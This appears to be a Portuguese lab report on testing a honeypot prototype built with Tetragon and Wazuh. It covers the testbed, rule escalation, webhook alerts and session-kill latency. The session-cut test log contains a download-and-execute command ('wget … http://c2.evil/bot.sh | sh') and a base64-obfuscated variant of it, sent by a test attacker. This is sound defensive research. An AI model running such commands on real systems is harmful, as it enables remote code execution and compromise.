# Relatório de experimentos

Este relatório reúne os testes do **protótipo 3** (honeypot com Tetragon e Wazuh) e as evidências de cada um. Ele separa três tipos de resultado:

- **Medido:** a saída foi vista e conferida durante o teste. Os trechos de saída estão neste arquivo.
- **Relatado:** quem rodou o teste informou o resultado, mas a saída não foi guardada.
- **A confirmar:** ainda não foi testado nesta forma.

Os horários estão em **UTC**, como nas máquinas do lab (Brasília = UTC − 3).

## 1. O testbed

| Item | Valor |
|---|---|
| Host físico | Proxmox VE 9.2, Intel Core i3-6006U |
| VM 101 "EBPF" (honeypot) | Ubuntu 26.04, kernel **7.0.0-42**, 2 vCPU, 2,5 GB de RAM, 32 GB de disco |
| Na VM 101 | Docker **29.9.2**, Sysbox **0.7.1**, Cilium Tetragon **v1.7.0** (contêiner), agente Wazuh **4.14.10** |
| Isca (L2) | contêiner Sysbox com systemd, `sshd` (OpenSSH 8.9p1) e Docker; imagens fixadas pelo digest |
| VM 102 "wazuh" | Ubuntu 24.04 (cloud image), 2 vCPU, 3,5 GB de RAM, 40 GB; Wazuh **4.14.10** all-in-one (manager, indexer, dashboard) |
| Atacante | CT 103 (Debian 12, 384 MB de RAM), Python 3 com paramiko |
| Rede | a rede de casa (bridge `vmbr0`), IPs fixos |

As versões ficam travadas com `apt-mark hold`, e as imagens de contêiner são baixadas pelo digest. Os arquivos de configuração para replicar estão em [`kit/`](../kit/). O passo a passo completo está em [`GUIA_INSTALACAO.md`](../GUIA_INSTALACAO.md).

## 2. Metodologia

1. Reconstrução **do zero**, seguindo **apenas** o `GUIA_INSTALACAO.md`, em 02 e 03/12/2026. Cada diferença entre o guia e o que aconteceu virou uma correção no guia (seção 5).
2. Aceite no fim de cada fase, com a saída esperada escrita no guia.
3. Testes funcionais T1 a T7 do [`docs/TESTES.md`](TESTES.md), com o atacante de teste.
4. Comparação com a validação anterior do protótipo 3 (23/11/2026), feita numa versão maior do lab, com firewall e quarentena (seção 4).

## 3. Resultados da reconstrução (02 e 03/12/2026)

| # | Teste | Esperado | Obtido | Tipo |
|---|---|---|---|---|
| 1 | Instalação do Wazuh (Fase 2) | `Installation finished` | terminou em **24 min** (10:26 → 10:50) | medido |
| 2 | Tetragon sem políticas (Fase 4) | 0 políticas; `tetragon.log` crescendo | 0 e 0; log com eventos | medido |
| 3 | Criação da isca, `hp-rebuild-l2` (Fase 4) | `_ping: OK`, 6 imagens, SSH 2222 | tudo OK em **57 s** | medido |
| 4 | Primeiro ataque, perfil A (Fase 6) | uma linha por comando | OK | relatado |
| 5 | Escalada com a pasta vazia (7.1) | `AVISO: nenhuma politica` | AVISO, pela regra 110041 | medido |
| 6 | Escalada com 4 políticas de exemplo (7.1) | 4 políticas carregadas | 4 políticas em `enforce`, pela regra 110041 | medido |
| 7 | Volta ao repouso (7.1) | nenhuma política carregada | nenhuma; pastas vazias | medido |
| 8 | Webhook, canal do painel (7.2) | `status_code 200` e registro `/notifications` | 200, `{"ok":true}`, registro gravado | medido |
| 9 | Webhook, integração do manager (7.2) | alerta de nível ≥ 12 em `/wazuh` | entregue **~1,4 s** depois do evento | medido |
| 10 | Corte de sessão, `wget` × 3 e ofuscada (7.3) | `SESSAO CAIU` em todas | **4/4** sessões cortadas | medido |
| 11 | T1 `hp-verifica-l1` (Fase 8) | 38 OK | sem falhas | relatado |
| 12 | T2 a T5 (Fase 8) | regras e buscas | sem falhas | relatado |

### Evidências

**Isca criada (teste 3):**
```
03:21:26 [+0s] 1/5 export
03:22:22 [+56s] 5/5 conferencia
  _ping: OK
  imagens em L2: 6
  ssh 2222: SSH-2.0-OpenSSH_8.9p
  wget em L2: /usr/bin/wget
  c2.evil em /etc/hosts: 1
03:22:23 [+57s] fim: 57 s
```

**Escalada (testes 5 e 6):** a mesma cadeia (`ssh admin@isca docker ps`), primeiro com a pasta `contencao` vazia e depois com as 4 políticas de exemplo:
```
dez  3 04:22:57 ebpf hp-escalada: AVISO: nenhuma politica em /usr/local/lib/hp/contencao; nada carregado (regra 110041)
dez  3 04:37:52 ebpf hp-escalada: contencao carregada pela escalada (regra 110041): cliente-docker-contencao-sys cliente-docker-contencao escape-mount-contencao-sys escape-mount-contencao
cliente-docker-contencao-sys enforce
cliente-docker-contencao enforce
escape-mount-contencao-sys enforce
escape-mount-contencao enforce
```

**Webhook (testes 8 e 9):**
```
{"recebido": "2026-12-03T05:05:04.480319+00:00", "caminho": "/notifications", "de": "127.0.0.1", "texto": "Test message content body for config id hp-webhook"}
{"recebido": "2026-12-03T09:55:55.707386+00:00", "caminho": "/wazuh", "de": "127.0.0.1", "alerta": {"timestamp": "2026-12-03T09:55:54.297+0000", "rule": {"level": 12, ...
```
O teste 9 usou uma linha `ERRO:` de teste no registro da escalada (regra 110035, nível 12), como o guia descreve.

**Corte de sessão (teste 10):** o tempo entre parênteses é medido pelo atacante, do envio do comando até a queda da sessão.
```
[B-20261203100835-1]  2 wget -qO- http://c2.evil/bot.sh | sh                         SESSAO CAIU (0.09 s)
[B-20261203100835-2]  2 wget -qO- http://c2.evil/bot.sh | sh                         SESSAO CAIU (0.05 s)
[B-20261203100835-3]  2 wget -qO- http://c2.evil/bot.sh | sh                         SESSAO CAIU (0.05 s)
[B-20261203100840]  2 echo d2dldCAtcU8tIGh0dHA6Ly9jMi5ldmlsL2JvdC5zaCB8IHNo | base SESSAO CAIU (0.06 s)
```
A variante ofuscada esconde o `wget` em base64. O log do `sshd` não mostra o comando, mas o Tetragon vê o `wget` real no kernel, e o corte o pega do mesmo jeito.

### Análise

- **Escalada.** A cadeia "login SSH + uso do Docker" foi reconhecida pela regra **110041** (janela de 10 min, nível 7) nas duas vezes. A 110042 (janela de 30 s, nível 13) não disparou. Como a 110041 tem nível 7, ela **não** gera webhook. Isso é coerente com as regras, mas mostra que, neste caminho, o alerta de nível alto vem das 110032 (políticas carregadas).
- **Corte.** As 4 sessões caíram entre **50 e 90 ms** do lado do atacante. A amostra é pequena. A medição maior está na seção 4.
- **Webhook.** O canal do painel funcionou com o endereço `127.0.0.1`. A alternativa de escutar no IP da VM 102 não foi necessária.

## 4. Validação anterior (23/11/2026, versão maior do lab)

Antes da versão atual, o protótipo 3 foi validado numa versão com mais peças: firewall do Proxmox para a isca, quarentena automática, canário de saúde e políticas carregadas desde o boot. Essa versão foi simplificada para a atual (Tetragon sem políticas, o resto como exemplo), porque era difícil de reproduzir. Os números dela continuam valendo para o que as duas versões têm em comum.

| Teste | Resultado |
|---|---|
| Conferência do servidor (`hp-verifica-l1` da época) | 45 OK, 0 falha |
| Eventos descartados pelo Wazuh (`events_dropped`) | **0** em 105 005 eventos processados |
| Indexer | `green` |
| Regressão das regras (`wazuh-logtest`) | 7 de 7 OK |
| Cadeia de escape: 1º contêiner escapa, 2º é bloqueado | o 2º recebeu **`Operation not permitted`** |
| Tempo da escalada (cadeia → contenção carregada) | **~12 s** |
| Corte de sessão, atacantes A e B | **20/20** sessões cortadas, 0 falha |
| Latência do corte, lado do servidor (execução do `wget` → SIGKILL no `sshd`), N = 100 | mediana **80 ms**, p95 **148 ms**, 76 % até 100 ms |
| Latência do corte, lado do atacante (envio → queda), N = 20 | mediana **140 ms** |

## 5. Problemas encontrados na reconstrução

Cada item virou uma correção no guia ou no `docs/PROBLEMAS.md`:

| Problema | Correção |
|---|---|
| O DNS do roteador de casa não respondia às VMs com IP fixo; o instalador do Wazuh falhou depois de 8 min por etapa | `DNS=1.1.1.1` e uma checagem `DNS_OK` antes de instalar (P17) |
| Blocos do PowerShell colados num PowerShell novo, sem as variáveis | todo bloco [WIN] recarrega as variáveis sozinho |
| O nome do administrador no `lab.env` diferente do criado no instalador do Ubuntu | checagem `ADMIN_OK` no 3.4 (P21) |
| Cópias de uma versão anterior da pasta nas VMs | o guia lista o que chegou em cada VM e ensina a renomear a cópia antiga |
| Blocos da VM 102 rodados como root (`~` vira `/root`) | aviso "sem `sudo -i`" na tabela de rótulos |
| O guia esperava a regra 110042 na escalada; disparou a 110041 | o guia aceita as duas |
| O guia dizia que a cadeia (nível 13) ia ao webhook; a 110041 é nível 7 | texto corrigido e um teste de nível 12 sob demanda |

## 6. Limitações e o que falta

- **VirtualBox:** a Parte 0B do guia e as variações de cada fase **não foram executadas**. Esse é o próximo teste.
- **A confirmar:** a sintaxe exata das buscas do T5 no painel 4.14, a lista de opções do `tetragon --help`, e se as 110032 chegam ao webhook.
- **A isca tem saída de rede**, sem firewall nesta versão (`docs/ARQUITETURA.md`, "Limites").
- **O primeiro passo de uma cadeia passa:** a escalada reage depois do evento (contenção assíncrona).
- **Amostras pequenas** na reconstrução: os números de desempenho vêm da validação de 23/11.
